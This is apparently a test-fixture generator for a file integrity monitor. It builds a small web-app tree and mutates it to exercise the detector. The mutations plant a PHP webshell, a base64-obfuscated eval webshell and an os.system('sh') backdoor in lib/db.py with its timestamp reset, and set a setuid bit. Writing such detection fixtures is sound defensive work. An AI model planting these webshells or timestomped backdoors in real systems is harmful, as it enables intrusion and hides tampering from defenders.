"""
Build a sample tree, and mutate it in known ways.

Same reasoning as the SSH project's log generator: the ground truth has to be
known for the tests to be worth anything. Here it matters even more, because
timestamp manipulation cannot be faked in a static fixture file - you have to
actually create files and actually set their mtimes back.

    python samples/scenario.py                  build fresh into samples/tree
    python samples/scenario.py --mutate         apply the changes to it

Typical demo:

    set FIM_KEY, then
    python samples/scenario.py
    python fim.py baseline samples/tree
    python samples/scenario.py --mutate
    python fim.py check samples/tree
"""

from __future__ import annotations

import argparse
import os
import shutil
import stat
import time
from pathlib import Path

HERE = Path(__file__).resolve().parent
TREE = HERE / "tree"
POSIX = os.name != "nt"

# A plausible little web application plus some system-ish config.
FILES = {
    "etc/app.conf": "listen = 0.0.0.0:8080\nworkers = 4\ndebug = false\n",
    "etc/users.conf": "admin:x:1000\ndeploy:x:1001\n",
    "bin/start.sh": "#!/bin/sh\nexec /usr/bin/python3 /opt/app/main.py\n",
    "bin/backup.sh": "#!/bin/sh\ntar czf /backup/app.tgz /opt/app\n",
    "www/index.php": "<?php\n// Home page\necho '<h1>Welcome</h1>';\n",
    "www/login.php": ("<?php\nsession_start();\n"
                      "$user = $_POST['user'] ?? '';\n"
                      "// credentials are checked against the database\n"
                      "echo htmlspecialchars($user);\n"),
    "www/uploads/.keep": "",
    "lib/util.py": "def slugify(s):\n    return s.strip().lower().replace(' ', '-')\n",
    "lib/db.py": "import sqlite3\n\n\ndef connect(path):\n    return sqlite3.connect(path)\n",
    "docs/README.md": "# App\n\nInternal service.\n",
}

# A legitimate file that LOOKS alarming. It is here on purpose: a detector that
# flags this is a detector that will be switched off. See GROUND_TRUTH.md.
FILES["bin/deploy.py"] = (
    "import subprocess\n\n\n"
    "def deploy(tag):\n"
    "    # fixed command, no untrusted input anywhere near it\n"
    "    subprocess.run(['git', 'checkout', tag], check=True)\n")

BASE_TIME = time.mktime((2026, 10, 1, 9, 0, 0, 0, 0, -1))


def build() -> None:
    """Create the tree from scratch, with stable timestamps."""
    if TREE.exists():
        shutil.rmtree(TREE)

    for rel, content in FILES.items():
        p = TREE / rel
        p.parent.mkdir(parents=True, exist_ok=True)
        p.write_text(content, encoding="utf-8")
        os.utime(p, (BASE_TIME, BASE_TIME))
        if POSIX:
            os.chmod(p, 0o755 if rel.startswith("bin/") else 0o644)

    print(f"built {len(FILES)} files under {TREE}")
    if not POSIX:
        print("note: running on Windows, so file modes were not set and the "
              "permission scenarios below will not be detectable.")


def mutate() -> dict[str, str]:
    """
    Apply every scenario. Returns {path: expected ChangeKind}.

    Each one exists to exercise a different branch of the classifier, and three
    of them exist to make sure it stays QUIET.
    """
    if not TREE.exists():
        raise SystemExit("no tree yet - run without --mutate first")

    expect: dict[str, str] = {}

    # 1. ORDINARY EDIT. Content and mtime both move. Routine, severity medium.
    p = TREE / "etc/app.conf"
    p.write_text(p.read_text() + "timeout = 30\n", encoding="utf-8")
    os.utime(p, (time.time(), time.time()))
    expect["etc/app.conf"] = "content"

    # 2. TIMESTOMP. The headline scenario. Edit the file, then put mtime back
    #    exactly where it was. A hash-only monitor sees "changed" and a
    #    timestamp-only monitor sees nothing; together they say "concealed".
    p = TREE / "lib/db.py"
    p.write_text(p.read_text() + "\n\ndef _debug_shell():\n    import os; os.system('sh')\n",
                 encoding="utf-8")
    os.utime(p, (BASE_TIME, BASE_TIME))
    expect["lib/db.py"] = "silent_edit"

    # 3. MTIME DRAGGED BACKWARDS. Timestamps do not move backwards on their own.
    p = TREE / "docs/README.md"
    p.write_text(p.read_text() + "\nUpdated.\n", encoding="utf-8")
    os.utime(p, (BASE_TIME - 86400 * 30, BASE_TIME - 86400 * 30))
    expect["docs/README.md"] = "mtime_regression"

    # 4. PERMISSION ESCALATION. Content identical, mode now setuid root. The
    #    classic quiet backdoor. POSIX only.
    if POSIX:
        p = TREE / "bin/backup.sh"
        os.chmod(p, 0o4755)
        os.utime(p, (BASE_TIME, BASE_TIME))
        expect["bin/backup.sh"] = "permission"

    # 5. WEBSHELL. New file, web directory, request variable into a sink.
    p = TREE / "www/uploads/thumb.php"
    p.write_text("<?php @system($_GET['c']); ?>\n", encoding="utf-8")
    expect["www/uploads/thumb.php"] = "added+webshell"

    # 6. OBFUSCATED WEBSHELL. No visible request variable; the decoder chain is
    #    the tell on its own.
    p = TREE / "www/cache.php"
    p.write_text("<?php eval(base64_decode('c3lzdGVtKCRfR0VUWydjJ10pOw==')); ?>\n",
                 encoding="utf-8")
    expect["www/cache.php"] = "added+webshell"

    # 7. DELETED.
    (TREE / "etc/users.conf").unlink()
    expect["etc/users.conf"] = "removed"

    # 8. QUIET: a benign new file that is NOT a webshell. New .md in docs.
    (TREE / "docs/CHANGELOG.md").write_text("# Changes\n\n- initial\n", encoding="utf-8")
    expect["docs/CHANGELOG.md"] = "added"

    # 9. QUIET: touched but not edited. Backup tools do this constantly. Should
    #    classify as timestamp_only, severity low, not as concealment.
    p = TREE / "lib/util.py"
    os.utime(p, (time.time(), time.time()))
    expect["lib/util.py"] = "timestamp_only"

    # 10. QUIET: untouched files must produce NOTHING. www/index.php,
    #     www/login.php (contains $_POST but no sink), bin/start.sh,
    #     bin/deploy.py (contains subprocess but no untrusted input).

    print("mutations applied:")
    for path, kind in sorted(expect.items()):
        print(f"  {kind:18s} {path}")
    if not POSIX:
        print("  (permission scenario skipped on Windows)")
    return expect


def main() -> None:
    ap = argparse.ArgumentParser(description="Build or mutate the sample tree")
    ap.add_argument("--mutate", action="store_true")
    args = ap.parse_args()
    if args.mutate:
        mutate()
    else:
        build()


if __name__ == "__main__":
    main()
